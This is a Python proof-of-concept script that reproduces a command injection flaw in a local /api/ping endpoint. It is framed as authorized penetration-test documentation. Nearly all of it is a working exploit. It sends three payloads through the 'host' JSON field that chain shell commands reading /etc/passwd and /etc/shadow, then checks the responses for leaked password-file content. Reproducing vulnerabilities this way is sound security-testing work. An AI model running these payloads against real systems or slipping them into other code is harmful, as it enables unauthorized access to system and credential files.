#!/usr/bin/env python3
"""
Vulnerability Documentation - Command Injection in /api/ping
Target: http://127.0.0.1:4001
Endpoint: POST /api/ping
Parameter: host (JSON body)
Found: Sun Dec 06, 2026
"""
import json
import requests
from datetime import datetime

def test_command_injection():
    """
    Demonstrates the command injection vulnerability found in /api/ping endpoint.
    This test is authorized for penetration testing purposes only.
    """
    
    BASE_URL = "http://127.0.0.1:4001"
    ENDPOINT = f"{BASE_URL}/api/ping"
    
    payloads = [
        {
            "name": "Read /etc/passwd via pipe",
            "payload": "8.8.8.8 | cat /etc/passwd",
            "description": "Injects command to read passwd file after ping command completes"
        },
        {
            "name": "Command chaining with semicolon",
            "payload": "8.8.8.8; cat /etc/passwd",
            "description": "Chains another command after ping using semicolon separator"
        },
        {
            "name": "Read any file",
            "payload": "127.0.0.1 && cat /etc/shadow",
            "description": "Attempt to read shadow password file (may require root)"
        }
    ]
    
    print("=" * 60)
    print(f"Command Injection Vulnerability - Reproduction")
    print(f"Target: {BASE_URL}")
    print(f"Date: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}")
    print("=" * 60)
    
    for test in payloads:
        print(f"\n[+] Test: {test['name']}")
        print(f"Description: {test['description']}")
        
        data = {"host": test['payload']}
        headers = {"Content-Type": "application/json"}
        
        try:
            response = requests.post(
                ENDPOINT,
                json=data,
                headers=headers,
                timeout=5
            )
            
            if response.status_code == 200:
                resp_data = response.json()
                if resp_data.get('ok') == True:
                    print(f"[✓] Request successful (HTTP {response.status_code})")
                    print(f"Command executed: {resp_data.get('command', 'N/A')}")
                    
                    # Check for injection evidence
                    stdout = resp_data.get('stdout', '')
                    if '/etc/passwd' in test['payload'] and 'root:x:0:' in stdout:
                        print(f"[!] VULNERABILITY CONFIRMED - Password file content retrieved")
                        print(f"Sample output line: {stdout.split(chr(10))[0]}")
            else:
                print(f"[-] Request failed: HTTP {response.status_code}")
                
        except Exception as e:
            print(f"[!] Error: {str(e)}")
    
    return True

if __name__ == "__main__":
    test_command_injection()

